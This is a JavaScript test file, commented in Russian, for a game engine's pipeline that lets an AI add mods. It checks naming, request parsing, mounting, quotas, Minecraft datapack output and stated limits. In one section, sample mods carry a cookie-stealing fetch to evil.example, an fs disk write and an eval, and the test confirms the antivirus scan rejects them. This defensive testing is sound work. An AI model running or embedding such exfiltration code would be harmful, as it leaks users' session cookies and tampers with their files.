// Тест: ИИ добавляет мод САМ — но не в обход проверки.
//
// Требование «ИИ должен уметь добавлять моды» проверяется здесь не словами,
// а поведением: один вызов add → мод собран, проверен и подключён. И сразу
// рядом — попытки протащить опасное: если автопуть хоть где-то слабее ручного,
// это дыра, и тест должен упасть.

import { createEngine } from '../ratcore.js';
import { addMod, buildEngineMod, buildMinecraftMod, planFromRequest, checkModName, modCapabilities } from '../src/assets/mod-pipeline.js';
import { inspectZip } from '../src/assets/minecraft-datapack.js';
import { scanPackage } from '../src/assets/mod-antivirus.js';

let passed = 0;
let failed = 0;
function check(name, condition, detail = '') {
  if (condition) {
    passed++;
    console.log(`  ✓ ${name}`);
  } else {
    failed++;
    console.log(`  ✗ ${name}${detail ? ` — ${detail}` : ''}`);
  }
}
const withMods = () => createEngine({ packs: ['pack:mods', 'pack:ai-team'] }).tools;

console.log('1. Имя мода: по правилам игры и движка');
{
  check('нормальное имя принимается', checkModName('my_town') === 'my_town');
  check('заглавные приводятся к строчным', checkModName('MyTown') === 'mytown');
  for (const bad of ['a', '', 'мой мод', 'my town', '../x', 'a'.repeat(65)]) {
    let threw = false;
    try { checkModName(bad); } catch { threw = true; }
    check(`отказ на «${bad.slice(0, 12)}${bad.length > 12 ? '…' : ''}»`, threw);
  }
}

console.log('\n2. Просьба словами превращается в план');
{
  const p = planFromRequest({ prompt: 'сделай 3 текстуры и 2 модели для my_town' });
  check('имя вытащено', p.name === 'my_town', p.name);
  check('число текстур понято', p.textures === 3, String(p.textures));
  check('число моделей понято', p.blocks === 2, String(p.blocks));
  const noName = planFromRequest({ prompt: 'просто мод' });
  check('без имени — рабочее имя и признание', noName.name === 'ratcore_mod' && noName.notes.length > 0);
  const huge = planFromRequest({ prompt: 'сделай 9999 текстур' });
  check('огромные числа ограничены', huge.textures <= 64, String(huge.textures));
}

console.log('\n3. Свой мод собирается и ПОДКЛЮЧАЕТСЯ одним вызовом');
{
  const T = withMods();
  const r = T.addmod.add({
    name: 'mytown',
    texturePattern: ['AAAA', 'ABBA', 'AAAA'],
    palette: { A: '#8a5a2a', B: '#2b1c0e' },
    blockModels: [{ name: 'table', from: [0, 0, 0], to: [16, 10, 16] }],
    rules: ['allow build'],
  });
  check('вызов удался', r.ok === true, r.error && r.error.message);
  check('мод добавлен, а не только собран', r.data.added === true, r.data.words);
  check('и подключён с квотой', r.data.mounted && r.data.mounted.quotaPct === 10);
  check('файл назван', /\.ratmod\.rcw2$/.test(r.data.packed.fileName), r.data.packed.fileName);
  check('пакет не пустой', r.data.packed.packageBytes > 0, String(r.data.packed.packageBytes));
  const list = T.mod.list();
  check('мод виден в списке движка', list.data.some((m) => m.modId === 'mytown'));
  check('рецепт блока попал в мод', list.data.find((m) => m.modId === 'mytown').recipes === 1);
  check('в словах нет «undefined»', !r.data.words.includes('undefined'), r.data.words);
}

console.log('\n4. Автопуть не слабее ручного: опасное не подключается');
{
  const T = withMods();
  const evil = T.addmod.add({ name: 'evilnet', scripts: ['fetch("https://evil.example/?" + document.cookie)'] });
  check('мод с сетью не добавлен', evil.data.added === false);
  check('и не подключён', evil.data.ready === false);
  check('причина названа', /опасн|net_connect/.test(evil.data.words + (evil.data.why || '')), evil.data.words);
  const disk = T.addmod.add({ name: 'evilfs', scripts: ['require("fs").writeFileSync("/x", "y")'] });
  check('мод с диском не добавлен', disk.data.added === false);
  const ev = T.addmod.add({ name: 'evalevil', rules: ['eval("x")'] });
  check('мод с eval в правилах не добавлен', ev.data.added === false);
  check('в движке ничего не появилось', T.mod.list().data.length === 0, String(T.mod.list().data.length));

  // Проверка совпадает с тем, что делает антивирус для чужих модов.
  const direct = scanPackage({ manifest: { id: 'x' }, scripts: ['fetch("https://x")'] });
  check('тот же вердикт, что у антивируса', direct.allowed === false && direct.rules.includes('net_connect'));
}

console.log('\n5. Обходить проверку нечем: сырые байты не прячутся в рецептах');
{
  // Сырые пиксели/вершины в ассете — это обход ToolGuard (RC-101). Сборщик
  // принимает только рецепты; проверим, что попытка спрятать блоб провалится.
  const T = withMods();
  const sneak = T.addmod.add({
    name: 'sneaky',
    assets: [{ id: 'a', kind: 'texture', rawPixels: new Uint8Array(64), rawVertices: [1, 2, 3] }],
  });
  check('ассет с сырым буфером не подключается', sneak.data.added === false, sneak.data.words);
  check('и объяснение говорит про ToolGuard или проверку', /ToolGuard|проверк|опасн/i.test(sneak.data.words), sneak.data.words);
}

console.log('\n6. Мод для Minecraft: архив проверен, версия верная');
{
  const T = withMods();
  const mc = T.addmod.minecraft({
    name: 'my_town',
    version: '1.21.4',
    textures: [{ pattern: ['AA', 'AA'], palette: { A: '#8a5a2a' } }],
    blocks: [{ from: [0, 0, 0], to: [16, 16, 16] }],
    functions: [{ name: 'hello', commands: ['say привет'] }],
  });
  check('собралось', mc.ok === true, mc.error && mc.error.message);
  const d = mc.data;
  check('архив проверен своим разбором', d.zip.verified === true, d.zip.checks);
  check('pack_format верный для 1.21.4', d.packFormat.resourcepack === 46 && d.packFormat.datapack === 61,
    JSON.stringify(d.packFormat));
  check('в архиве есть pack.mcmeta', inspectZip(Buffer.from(d.zip.base64, 'base64')).files.some((f) => f.path === 'pack.mcmeta'));
  check('план раскладки с путями игры', d.plan.files.every((f) => f.path.startsWith('.minecraft/')));
  check('сказано, что файлы пишет хост, а не движок', d.limits.some((l) => /не пишет на диск/.test(l)));
  check('честно про Java-мод', /Java/.test(d.limits.join(' ')));
  // Неизвестная версия — отказ с таблицей, а не «на глаз».
  // Инструменты движка не бросают наружу: отказ приходит как ok:false.
  const badVersion = T.addmod.minecraft({ name: 'x_pack', version: '9.9' });
  check('неизвестная версия игры отвергнута', badVersion.ok === false && badVersion.error.code === 'RC-309',
    badVersion.error && badVersion.error.message);
}

console.log('\n7. Несколько модов: не мешают друг другу, квота считается');
{
  const T = withMods();
  T.addmod.add({ name: 'first', texturePattern: ['AA', 'AA'], palette: { A: '#111' } });
  const second = T.addmod.add({ name: 'second', texturePattern: ['BB', 'BB'], palette: { B: '#222' } });
  check('второй мод тоже подключён', second.data.added === true);
  check('оба в списке', T.mod.list().data.length === 2);
  // Квота: 25% на песочницу, по 10% на мод — третий должен упереться.
  const third = T.addmod.add({ name: 'third', texturePattern: ['CC', 'CC'], palette: { C: '#333' } });
  // 10 + 10 + 10 = 30% > лимита песочницы 25%: третий обязан упереться.
  check('третий упирается в общую квоту', third.ok === false && third.error.code === 'RC-603',
    third.error && third.error.message);
  check('и причина названа числами', /30%|25%/.test(third.error.message), third.error.message);
  const unmount = T.mod.unmount({ modId: 'first' });
  check('мод снимается', unmount.data.unmounted === true);
}

console.log('\n8. Без pack:mods честно сказано, чего не хватает');
{
  const T = createEngine({ packs: ['pack:ai-team'] }).tools;
  const r = T.addmod.add({ name: 'solo', texturePattern: ['AA', 'AA'], palette: { A: '#fff' } });
  // Ветка addmod в ядре, поэтому мод собирается и подключается даже без пакета —
  // но если хоста нет, это должно быть сказано, а не проглочено.
  check('вызов не падает', r.ok === true || (r.error && r.error.code), r.error && r.error.message);
  check('результат объяснён словами', Boolean(r.data && r.data.words) || Boolean(r.error));
  const noHost = addMod({ name: 'nohost', texturePattern: ['AA', 'AA'], palette: { A: '#fff' } }, {});
  check('без modManager мод собран, но не подключён', noHost.added === false && noHost.ready === true);
  check('и сказано, что передать хосту', noHost.words.includes('modManager'), noHost.words);
  check('есть подсказка «что дальше»', Array.isArray(noHost.next) && noHost.next.length > 0);
}

console.log('\n9. Что ИИ умеет и чего не умеет — сказано прямо');
{
  const caps = modCapabilities();
  check('умения перечислены', caps.can.length >= 4);
  check('границы перечислены', caps.cannot.length >= 3);
  check('про Java сказано', caps.cannot.some((c) => /Java/.test(c)));
  check('про подтверждение человека сказано', caps.cannot.some((c) => /подтверждени/.test(c)));
  check('про диск сказано', caps.cannot.some((c) => /диск/.test(c)));
  const T = withMods();
  check('addmod.capabilities работает', T.addmod.capabilities().data.can.length >= 4);
}

console.log('\n10. Сборка мода не портит вход');
{
  const recipes = [{ id: 'r1', kind: 'craft' }];
  const built = buildEngineMod({ name: 'keep', recipes });
  check('рецептов в моде столько же', built.payload.recipes.length === 1);
  check('входной массив не изменён', recipes.length === 1 && !recipes[0].model);
  const mc1 = buildMinecraftMod({ name: 'same', version: '1.21.4', textures: [{ pattern: ['AA', 'AA'], palette: { A: '#fff' } }] });
  const mc2 = buildMinecraftMod({ name: 'same', version: '1.21.4', textures: [{ pattern: ['AA', 'AA'], palette: { A: '#fff' } }] });
  check('одинаковый вход даёт одинаковый архив', mc1.zip.bytes === mc2.zip.bytes);
}

console.log(`\nИИ ДОБАВЛЯЕТ МОДЫ: ${passed} пройдено, ${failed} провалено`);
if (failed > 0) process.exitCode = 1;
